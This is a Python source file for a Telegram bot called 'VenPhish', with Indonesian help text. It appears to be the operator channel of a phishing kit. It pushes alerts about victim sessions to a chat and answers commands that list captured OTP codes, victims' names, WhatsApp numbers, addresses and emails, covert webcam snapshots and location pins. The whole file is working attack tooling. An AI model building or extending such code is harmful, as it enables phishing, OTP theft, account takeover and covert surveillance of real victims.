import asyncio
import html
import re
from pathlib import Path

import httpx

from app.config import settings
from app.services.logging import error as log_error

# Max rows rendered per command; Telegram caps a message at 4096 chars.
MAX_ROWS = 10
MAX_TEXT = 4000

HELP_TEXT = (
    "<b>VenPhish bot</b>\n"
    "/sessions [n] - sesi terbaru\n"
    "/session [id] - ringkasan satu sesi\n"
    "/cam [id] [n] - camshot terbaru sebagai foto\n"
    "/loc [id] - lokasi terakhir (pin peta)\n"
    "/orders [id] - order per nomor WA\n"
    "/otp [id] - kode OTP tertangkap\n"
    "/help - daftar perintah\n"
    "Tanpa [id] dipakai sesi terbaru. [id] boleh 8 karakter pertama."
)

_CMD_RE = re.compile(r"^/([a-z]+)(?:@\w+)?(?:\s+(.*))?$", re.IGNORECASE)

# --- outbound ---------------------------------------------------------------

def esc(value) -> str:
    """Escape dynamic text; payloads contain <, &, _ etc."""
    return html.escape(str(value) if value is not None else "-")

def _session_link(session_id: str) -> str:
    return f"{settings.ADMIN_BASE_URL.rstrip('/')}/dashboard/session/{session_id}"

def format_message(kind: str, session_id: str, payload: dict) -> str:
    lines = [f"<b>{esc(kind)}</b>", f"Session: <code>{esc(session_id)}</code>"]
    for key, value in payload.items():
        if key.endswith("_id") and key != "order_id":
            continue
        lines.append(f"{esc(key)}: <code>{esc(value)}</code>")
    if session_id:
        lines.append(_session_link(session_id))
    return "\n".join(lines)

async def _api(method: str, client: httpx.AsyncClient, payload: dict) -> dict | None:
    token = settings.TELEGRAM_BOT_TOKEN
    if not token:
        return None
    try:
        r = await client.post(f"https://api.telegram.org/bot{token}/{method}", json=payload)
        if r.status_code != 200:
            log_error("telegram.send_failed", {"method": method, "status": r.status_code, "body": r.text[:300]})
            return None
        return r.json()
    except Exception as exc:
        log_error("telegram.exception", {"method": method, "error": repr(exc)})
        return None

async def send_message(client: httpx.AsyncClient, text: str, chat_id: str | None = None) -> dict | None:
    return await _api("sendMessage", client, {
        "chat_id": chat_id or settings.TELEGRAM_CHAT_ID,
        "text": text[:MAX_TEXT],
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    })

async def send_location(client: httpx.AsyncClient, lat: float, lng: float, chat_id: str | None = None) -> dict | None:
    return await _api("sendLocation", client, {"chat_id": chat_id or settings.TELEGRAM_CHAT_ID, "latitude": lat, "longitude": lng})

async def send_photo(client: httpx.AsyncClient, path: str, caption: str = "", chat_id: str | None = None) -> dict | None:
    target = chat_id or settings.TELEGRAM_CHAT_ID
    token = settings.TELEGRAM_BOT_TOKEN
    p = Path(path)
    if not token or not p.is_file():
        return None
    try:
        with p.open("rb") as fh:
            r = await client.post(
                f"https://api.telegram.org/bot{token}/sendPhoto",
                data={"chat_id": target, "caption": caption[:1000], "parse_mode": "HTML"},
                files={"photo": (p.name, fh, "image/jpeg")},
            )
        if r.status_code == 200:
            return r.json()
        # Too big or odd dimensions: deliver as a document instead.
        with p.open("rb") as fh:
            r = await client.post(
                f"https://api.telegram.org/bot{token}/sendDocument",
                data={"chat_id": target, "caption": caption[:1000], "parse_mode": "HTML"},
                files={"document": (p.name, fh, "image/jpeg")},
            )
        if r.status_code != 200:
            log_error("telegram.send_failed", {"method": "sendPhoto", "status": r.status_code, "body": r.text[:300]})
            return None
        return r.json()
    except Exception as exc:
        log_error("telegram.exception", {"method": "sendPhoto", "error": repr(exc)})
        return None

# New session, form submit, OTP received, first camshot, spear verification.
ALERT_KINDS = {"session.created", "order.submitted", "otp.captured", "camshot.created",
               "spear.verified", "spear.failed"}
async def handle_event(kind: str, session_id: str, payload: dict):
    token = settings.TELEGRAM_BOT_TOKEN
    chat_id = settings.TELEGRAM_CHAT_ID
    if not token or not chat_id or kind not in ALERT_KINDS:
        return
    if kind == "camshot.created" and not payload.get("first"):
        return
    async with httpx.AsyncClient(timeout=10.0) as client:
        if kind == "camshot.created" and payload.get("path"):
            caption = f"<b>camshot</b>\nSession: <code>{esc(session_id)}</code>\n{_session_link(session_id)}"
            if await send_photo(client, payload["path"], caption):
                return
        await send_message(client, format_message(kind, session_id, payload))

# --- inbound ----------------------------------------------------------------

def _db():
    from app.database import SessionLocal
    return SessionLocal()

def _resolve_session(db, ref: str | None):
    """Exact id, unique prefix, or the newest session when ref is empty.

    Returns (session, None) on success or (None, message) when ambiguous/missing.
    """
    from app.models import Session as SessionModel
    q = db.query(SessionModel).order_by(SessionModel.created_at.desc(), SessionModel.id.desc())
    if not ref:
        s = q.first()
        return (s, None) if s else (None, "Belum ada sesi.")
    s = db.query(SessionModel).filter(SessionModel.id == ref).first()
    if s:
        return s, None
    rows = [r for r in q.all() if r.id.startswith(ref)]
    if len(rows) == 1:
        return rows[0], None
    if not rows:
        return None, f"Sesi <code>{esc(ref)}</code> tidak ditemukan."
    lines = ["<b>Prefix ambigu</b>, pakai id lebih panjang:"]
    lines += [f"<code>{esc(r.id)}</code> {esc(r.flow_state)}" for r in rows[:MAX_ROWS]]
    return None, "\n".join(lines)

def _rows(rows, header: str, fmt) -> str:
    lines = [header]
    lines += [fmt(r) for r in rows[:MAX_ROWS]]
    if len(rows) > MAX_ROWS:
        lines.append(f"... dan {len(rows) - MAX_ROWS} lagi")
    return "\n".join(lines)

def _cmd_sessions(db, args: list[str]) -> str:
    from app.models import Camshot, OTPEvent, Order
    from app.models import Session as SessionModel
    try:
        n = max(1, min(int(args[0]) if args else MAX_ROWS, 50))
    except ValueError:
        n = MAX_ROWS
    rows = db.query(SessionModel).order_by(SessionModel.created_at.desc(), SessionModel.id.desc()).limit(n).all()
    if not rows:
        return "Belum ada sesi."
    out = [f"<b>Sesi terbaru</b> ({len(rows)})"]
    for s in rows:
        orders = db.query(Order).filter(Order.session_id == s.id).count()
        otps = db.query(OTPEvent).filter(OTPEvent.session_id == s.id).count()
        cams = db.query(Camshot).filter(Camshot.session_id == s.id).count()
        out.append(
            f"<code>{esc(s.id[:8])}</code> {esc(s.flow_state)} {esc((s.created_at or '')[:16])}"
            f" ip={esc(s.ip)} o={orders} otp={otps} cam={cams}"
        )
    return "\n".join(out)

def _cmd_session(db, args: list[str]) -> str:
    from app.models import Camshot, Location, OTPEvent, Order
    s, err = _resolve_session(db, args[0] if args else None)
    if not s:
        return err
    orders = db.query(Order).filter(Order.session_id == s.id).count()
    otps = db.query(OTPEvent).filter(OTPEvent.session_id == s.id).count()
    cams = db.query(Camshot).filter(Camshot.session_id == s.id).count()
    locs = db.query(Location).filter(Location.session_id == s.id).count()
    return (
        f"<b>Session</b> <code>{esc(s.id)}</code>\n"
        f"flow: {esc(s.flow_state)}\ncreated: {esc(s.created_at)}\nlast seen: {esc(s.last_seen)}\n"
        f"ip: {esc(s.ip)}\norders: {orders} otp: {otps} camshots: {cams} lokasi: {locs}\n"
        f"{_session_link(s.id)}"
    )

def _cmd_orders(db, args: list[str]) -> str:
    from app.models import Order
    s, err = _resolve_session(db, args[0] if args else None)
    if not s:
        return err
    rows = db.query(Order).filter(Order.session_id == s.id).order_by(Order.id.desc()).all()
    if not rows:
        return f"Sesi <code>{esc(s.id[:8])}</code>: belum ada order."
    out, seen = [f"<b>Orders</b> <code>{esc(s.id[:8])}</code>"], set()
    for o in rows:
        key = o.wa_number or f"#{o.id}"
        if key in seen or len(seen) >= MAX_ROWS:
            continue
        seen.add(key)
        out.append(
            f"#{o.id} {esc(o.name)} {esc(o.wa_number)} {esc(o.product)}\n"
            f"  {esc(o.address)} | {esc(o.email)} | {esc((o.created_at or '')[:16])}"
        )
    return "\n".join(out)

def _cmd_otp(db, args: list[str]) -> str:
    from app.models import OTPEvent
    s, err = _resolve_session(db, args[0] if args else None)
    if not s:
        return err
    rows = db.query(OTPEvent).filter(OTPEvent.session_id == s.id).order_by(OTPEvent.id.desc()).all()
    if not rows:
        return f"Sesi <code>{esc(s.id[:8])}</code>: belum ada OTP."
    return _rows(rows, f"<b>OTP</b> <code>{esc(s.id[:8])}</code>",
                 lambda o: f"<code>{esc(o.code)}</code> {esc(o.status)} {esc((o.created_at or '')[:16])}")

def _cmd_loc(db, args: list[str]):
    """Returns (text, (lat, lng) | None) so the caller can send a map pin."""
    from app.models import Location
    s, err = _resolve_session(db, args[0] if args else None)
    if not s:
        return err, None
    row = db.query(Location).filter(Location.session_id == s.id).order_by(Location.id.desc()).first()
    if not row or row.lat is None or row.lng is None:
        return f"Sesi <code>{esc(s.id[:8])}</code>: belum ada lokasi.", None
    text = (
        f"<b>Lokasi</b> <code>{esc(s.id[:8])}</code>\n"
        f"{row.lat}, {row.lng} source={esc(row.source)} accuracy={esc(row.accuracy)}\n"
        f"{esc((row.created_at or '')[:16])}\nhttps://maps.google.com/?q={row.lat},{row.lng}"
    )
    return text, (row.lat, row.lng)

def _cmd_cam(db, args: list[str]):
    """Returns (caption, camshot_path | None) for send_photo."""
    from app.models import Camshot
    ref = args[0] if args else None
    index = 1
    if ref and ref.isdigit() and len(args) == 1:
        ref, index = None, int(ref)
    elif len(args) > 1 and args[1].isdigit():
        index = int(args[1])
    s, err = _resolve_session(db, ref)
    if not s:
        return err, None
    rows = db.query(Camshot).filter(Camshot.session_id == s.id).order_by(Camshot.id.desc()).all()
    if not rows:
        return f"Sesi <code>{esc(s.id[:8])}</code>: belum ada camshot.", None
    index = max(1, min(index, len(rows)))
    c = rows[index - 1]
    caption = (
        f"<b>Camshot {index}/{len(rows)}</b> <code>{esc(s.id[:8])}</code>\n"
        f"{esc(c.width)}x{esc(c.height)} {esc((c.created_at or '')[:16])}"
    )
    return caption, c.path

async def send_reply(text: str, chat_id: str) -> dict | None:
    async with httpx.AsyncClient(timeout=10.0) as client:
        return await send_message(client, text, chat_id)

async def handle_update(update: dict) -> None:
    """Dispatch one Telegram update. Only the configured chat is served."""
    msg = update.get("message") or {}
    chat_id = str((msg.get("chat") or {}).get("id", ""))
    text = (msg.get("text") or "").strip()
    if not chat_id or not text:
        return
    if chat_id != str(settings.TELEGRAM_CHAT_ID).strip():
        log_error("telegram.ignored_chat", {"chat_id": chat_id})
        return
    m = _CMD_RE.match(text)
    if not m:
        return
    cmd, raw = m.group(1).lower(), (m.group(2) or "").split()
    if cmd in ("start", "help"):
        await send_reply(HELP_TEXT, chat_id)
        return
    handlers = {"sessions": _cmd_sessions, "session": _cmd_session,
                "orders": _cmd_orders, "otp": _cmd_otp}
    pin = None
    with _db() as db:
        if cmd in handlers:
            reply = handlers[cmd](db, raw)
        elif cmd == "loc":
            reply, pin = _cmd_loc(db, raw)
        elif cmd == "cam":
            reply, path = _cmd_cam(db, raw)
            if path:
                async with httpx.AsyncClient(timeout=30.0) as client:
                    if await send_photo(client, path, reply, chat_id):
                        return
                reply += "\n(file camshot tidak bisa dikirim)"
        else:
            reply = f"Perintah tidak dikenal: /{esc(cmd)}\nKetik /help."
    await send_reply(reply, chat_id)
    if pin:
        async with httpx.AsyncClient(timeout=10.0) as client:
            await send_location(client, pin[0], pin[1], chat_id)

async def poll_updates(stop: asyncio.Event | None = None) -> None:
    """Long-poll getUpdates and dispatch commands until cancelled."""
    token = settings.TELEGRAM_BOT_TOKEN
    if not token or not settings.TELEGRAM_CHAT_ID:
        return
    offset, backoff = 0, 1
    async with httpx.AsyncClient(timeout=40.0) as client:
        await _api("deleteWebhook", client, {"drop_pending_updates": True})
        while not (stop and stop.is_set()):
            try:
                r = await client.get(
                    f"https://api.telegram.org/bot{token}/getUpdates",
                    params={"offset": offset, "timeout": 25, "allowed_updates": '["message"]'},
                )
                if r.status_code != 200:
                    log_error("telegram.poll_failed", {"status": r.status_code, "body": r.text[:200]})
                    await asyncio.sleep(backoff)
                    backoff = min(backoff * 2, 60)
                    continue
                backoff = 1
                for update in r.json().get("result", []):
                    offset = update["update_id"] + 1
                    await handle_update(update)
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                log_error("telegram.poll_exception", {"error": repr(exc)})
                await asyncio.sleep(backoff)
                backoff = min(backoff * 2, 60)

